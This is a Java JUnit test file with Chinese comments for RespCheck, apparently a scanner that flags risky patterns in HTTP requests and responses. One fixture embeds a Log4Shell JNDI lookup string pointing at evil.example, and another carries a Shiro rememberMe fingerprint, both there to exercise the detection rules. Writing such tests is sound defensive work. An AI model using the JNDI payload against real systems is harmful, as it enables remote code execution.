package com.intertraveler.respcheck;

import org.junit.jupiter.api.Test;

import java.io.File;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * 手工验证用测试：构造一段存在问题的报文，跑一遍扫描并把结果打印出来。
 * 这类夹具标记就能命中，方便观察报文切分、命中去重、排序、截断等各类边界。
 */
public class RespCheckBoundaryTest {

    /** 夹具标记：与 rules/test.yaml 里 RC-TEST-MARKER 的 pattern 一致。 */
    private static final String MARKER = "__RESPCHECK_TEST_MARKER__";

    /** 输入退化：null 与空串。 */
    @Test
    void checkNullAndEmptyInput() {
        title("null 与空串");

        ScanResult bothNull = RespCheck.scan(null, null);
        System.out.println("--- 两侧都传 null ---");
        printResult(bothNull);

        System.out.println("--- 只有响应 ---");
        printResult(RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\n" + MARKER));

        System.out.println("--- 只有请求 ---");
        printResult(RespCheck.scan("GET /x HTTP/1.1\r\n\r\n" + MARKER, null));

        ScanResult bothEmpty = RespCheck.scan("", "");
        System.out.println("--- 两侧都是空串 ---");
        printResult(bothEmpty);

        // null 与空串都等于「没有报文」，不应产生任何命中。
        assertHits(bothNull);
        assertHits(bothEmpty);
    }

    /** 没有空行分隔：整份报文被当成体段，头部里的内容也会落进 body。 */
    @Test
    void checkNoSeparator() {
        title("没有空行分隔");

        // 有请求头，但结尾没有空行 → 头部被整体当成 body
        String req =
                "POST /hello HTTP/1.1\r\n"
                        + "Host: demo.internal\r\n"
                        + "X-Debug-Token: abc123\r\n"
                        + "X-Note: " + MARKER;

        ScanResult noSeparator = RespCheck.scan(req, null);
        System.out.println("--- 请求有头但无空行结尾 ---");
        printResult(noSeparator);

        // 纯文本，没有报文结构
        ScanResult notHttp = RespCheck.scan(MARKER, "just some text");
        System.out.println("--- 完全不是 HTTP 报文 ---");
        printResult(notHttp);

        // 没有空行分隔，整份报文都算体段：X-Debug-Token 落到 request.body，
        // 限定 request.headers 的规则因此不命中，只剩通用规则命中在 request.body。
        assertHits(noSeparator, "RC-TEST-MARKER@request.body");
        assertHits(notHttp, "RC-TEST-MARKER@request.body");
    }

    /** 只用 LF 换行的报文。 */
    @Test
    void checkLfOnlyMessage() {
        title("LF 换行报文");

        String res =
                "HTTP/1.1 200 OK\n"
                        + "Set-Cookie: rememberMe=deleteMe; Path=/\n"
                        + "\n"
                        + MARKER;

        ScanResult result = RespCheck.scan(null, res);
        printResult(result);

        // 只有 LF 换行也要切分成功：Shiro 指纹落在响应头，夹具标记落在响应体。
        assertHits(result,
                "RC-JVM-SHIRO-REMEMBERME@response.headers",
                "RC-TEST-MARKER@response.body");
    }

    /** 同一条规则在四个扫描段各命中一次。 */
    @Test
    void checkHitInEverySection() {
        title("四个扫描段各命中一次");

        String req =
                "POST /hello HTTP/1.1\r\n"
                        + "Host: demo.internal\r\n"
                        + "X-Note: " + MARKER + "\r\n"
                        + "\r\n"
                        + MARKER;

        String res =
                "HTTP/1.1 200 OK\r\n"
                        + "X-Note: " + MARKER + "\r\n"
                        + "\r\n"
                        + MARKER;

        ScanResult result = RespCheck.scan(req, res);
        printResult(result);

        // 四个扫描段各命中一次。
        assertHits(result,
                "RC-TEST-MARKER@request.body",
                "RC-TEST-MARKER@request.headers",
                "RC-TEST-MARKER@response.body",
                "RC-TEST-MARKER@response.headers");
    }

    /** 段级排除：同段出现 exclude 命中时，该规则在这一段不报。 */
    @Test
    void checkExcludeSuppresses() {
        title("段级排除");

        ScanResult debugFlag = RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\ndebug-flag enabled");
        System.out.println("--- 响应体含 debug-flag ---");
        printResult(debugFlag);

        ScanResult blocked = RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\ndebug-flag enabled waf blocked");
        System.out.println("--- 响应体含 debug-flag 且含 waf blocked ---");
        printResult(blocked);

        // 同段出现 waf blocked 时，这条规则在该段整段不报。
        assertHits(debugFlag, "RC-TEST-RESPONSE-BODY-EXCLUDE@response.body");
        assertHits(blocked);
    }

    /** 命中内容完全相同时去重。 */
    @Test
    void checkDedup() {
        title("命中去重");

        ScanResult result = RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\n" + MARKER + " and " + MARKER);
        printResult(result);

        // 命中内容完全相同，只保留一条。
        assertHits(result, "RC-TEST-MARKER@response.body");
    }

    /** 结果排序：severity 降序 → id 升序 → target 升序。 */
    @Test
    void checkSortOrder() {
        title("结果排序");

        String req =
                "POST /hello HTTP/1.1\r\n"
                        + "X-Debug-Token: abc123\r\n"
                        + "\r\n"
                        + MARKER;

        String res =
                "HTTP/1.1 200 OK\r\n"
                        + "Set-Cookie: rememberMe=deleteMe; Path=/\r\n"
                        + "\r\n"
                        + "{\"msg\":\"${jndi:ldap://evil.example/a}\",\"note\":\"" + MARKER + "\",\"mode\":\"debug-flag\"}";

        ScanResult result = RespCheck.scan(req, res);
        printResult(result);

        // 严重优先排序：critical → high → low → info，同级按 id 升序。
        assertHits(result,
                "RC-JVM-LOG4J-JNDI@response.body",
                "RC-JVM-SHIRO-REMEMBERME@response.headers",
                "RC-TEST-MARKER@request.body",
                "RC-TEST-MARKER@response.body",
                "RC-TEST-REQUEST-HEADER@request.headers",
                "RC-TEST-RESPONSE-BODY-EXCLUDE@response.body");
    }

    /** 命中片段超过 500 字符时被截断。 */
    @Test
    void checkLongMatchTruncated() {
        title("命中片段截断");

        StringBuilder body = new StringBuilder();
        for (int i = 0; i < 600; i++) {
            body.append('x');
        }

        ScanResult result = RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\n" + body);
        printResult(result);

        for (Finding finding : result.getFindings()) {
            System.out.println("[片段长度] " + finding.getMatch().length() + "（原始命中 600 字符，截断上限 500）");
        }

        // 命中片段被截断到 500 字符。
        List<Finding> findings = assertHits(result, "RC-TEST-LONG-MATCH@response.body");
        assertEquals(500, findings.get(0).getMatch().length(), "命中片段应截断到 500 字符");
    }

    /** 外部规则集：指定外部规则文件或目录后，外部规则与内置规则叠加生效。 */
    @Test
    void checkExternalRuleSet() {
        title("外部规则集");

        String req =
                "POST /api/v1/orders HTTP/1.1\r\n"
                        + "Host: order-api.corp.internal\r\n"
                        + "X-Debug-Token: dbg-9f3c1a\r\n"
                        + "X-Internal-Route: /internal/order-db-03\r\n"
                        + "Content-Type: application/json\r\n"
                        + "\r\n"
                        + "{\"customerId\":\"C20250812\"}";

        String res =
                "HTTP/1.1 200 OK\r\n"
                        + "Content-Type: application/json\r\n"
                        + "Server: nginx\r\n"
                        + "\r\n"
                        + "{\"orderId\":\"ORD-20250812-00921\",\"customerId\":\"C20250812\","
                        + "\"employeeId\":\"E10293\",\"upstream\":\"app.staging.corp.internal\"}";

        // 1) 指定单个外部规则文件：只加载这一份，外部规则与内置规则叠加生效
        ScanResult single = RespCheck.scan(req, res, examplePath("internal-rules.yaml"));
        System.out.println("--- 指定单个外部规则文件 examples/internal-rules.yaml ---");
        printResult(single);

        // 2) 指定外部规则目录：目录下所有 *.yaml 合并成一份规则集
        ScanResult directory = RespCheck.scan(req, res, examplesDir());
        System.out.println("--- 指定外部规则目录 examples/（多文件合并）---");
        printResult(directory);

        // 3) 外部规则文件读不到：记一条错误，内置规则照常扫描
        ScanResult missing = RespCheck.scan(req, res, examplePath("not-exist.yaml"));
        System.out.println("--- 外部规则文件不存在 ---");
        printResult(missing);

        // 外部规则命中，内置规则（RC-TEST-REQUEST-HEADER）也没被覆盖掉。
        assertHasHits(single,
                "RC-INT-NON-PROD-HOST@response.body",
                "RC-INT-ADMIN-HEADER@request.headers",
                "RC-INT-INTERNAL-HOSTNAME@request.headers",
                "RC-INT-INTERNAL-HOSTNAME@response.body",
                "RC-INT-CUSTOMER-ID@response.body",
                "RC-INT-EMPLOYEE-ID@response.body",
                "RC-TEST-REQUEST-HEADER@request.headers");

        // 目录扫描把同目录的另一份示例规则也合并进来了。
        assertHasHits(directory,
                "RC-CUSTOM-DEBUG-ENDPOINT@request.headers",
                "RC-INT-NON-PROD-HOST@response.body",
                "RC-TEST-REQUEST-HEADER@request.headers");

        // 外部规则读不到只影响外部规则，内置规则照常工作。
        assertEquals(1, missing.getErrors().size());
        assertHasHits(missing, "RC-TEST-REQUEST-HEADER@request.headers");
    }

    /**
     * 断言命中列表里包含给定的 {@code 规则id@扫描段}。
     *
     * <p>只查「该有的命中在不在」，不查命中条数与顺序：内置规则库会持续扩充，
     * 命中总数本来就不稳定。
     */
    private static void assertHasHits(ScanResult result, String... expected) {
        List<String> actual = new ArrayList<String>();
        for (Finding finding : result.getFindings()) {
            actual.add(finding.getId() + "@" + finding.getTargets().get(0));
        }

        for (String key : expected) {
            assertTrue(actual.contains(key), "缺少命中 " + key + "，实际命中：" + actual + describeErrors(result));
        }
    }

    /** examples 目录：从工作目录逐级上溯，直到找到 examples 目录。 */
    private static String examplesDir() {
        Path dir = Paths.get(System.getProperty("user.dir")).toAbsolutePath();
        while (dir != null) {
            Path candidate = dir.resolve("examples");
            if (Files.isDirectory(candidate)) {
                return candidate.toString();
            }
            dir = dir.getParent();
        }
        throw new IllegalStateException("找不到 examples 目录");
    }

    /** examples 目录下的某个文件，不要求它存在。 */
    private static String examplePath(String fileName) {
        return examplesDir() + File.separator + fileName;
    }

    /**
     * 断言命中列表与期望一致，每个期望项写成 {@code 规则id@扫描段}。
     *
     * <p>一次调用同时校验四件事：命中条数、命中的是哪条规则、落在哪个扫描段、
     * 以及排序是否正确。期望列表为空时表示不应有任何命中。
     *
     * <p>失败信息里附带扫描错误，方便判断是不是规则文件本身出了问题。
     */
    private static List<Finding> assertHits(ScanResult result, String... expected) {
        List<String> actual = new ArrayList<String>();
        for (Finding finding : result.getFindings()) {
            actual.add(finding.getId() + "@" + finding.getTargets().get(0));
        }

        assertEquals(Arrays.asList(expected), actual, "命中列表与期望不符" + describeErrors(result));

        return result.getFindings();
    }

    /** 把扫描错误拼成可读文本，用于断言失败时定位问题。 */
    private static String describeErrors(ScanResult result) {
        if (result.getErrors().isEmpty()) {
            return "";
        }

        StringBuilder text = new StringBuilder("；扫描错误：");
        for (ScanResult.ScanError error : result.getErrors()) {
            text.append('[').append(error.getStage()).append(' ')
                    .append(error.getRuleId()).append(' ')
                    .append(error.getMessage()).append(']');
        }
        return text.toString();
    }

    /** 打印一个场景标题。 */
    private static void title(String name) {
        System.out.println("========== 场景：" + name + " ==========");
        System.out.println();
    }

    /** 打印扫描结果：JSON + 逐条命中。 */
    private static void printResult(ScanResult result) {
        System.out.println("========== 扫描结果 ==========");
        System.out.println(result.toPrettyJson());
        System.out.println();

        for (Finding finding : result.getFindings()) {
            System.out.println("[命中] " + finding.getId()
                    + "  target=" + finding.getTargets()
                    + "  match=" + finding.getMatch()
                    + "  tags=" + finding.getTags());
            System.out.println("  description=" + finding.getDescription());
        }

        for (ScanResult.ScanError error : result.getErrors()) {
            System.out.println("[错误] stage=" + error.getStage()
                    + "  source=" + error.getSource()
                    + "  ruleId=" + error.getRuleId()
                    + "  message=" + error.getMessage());
        }

        System.out.println();
    }
}
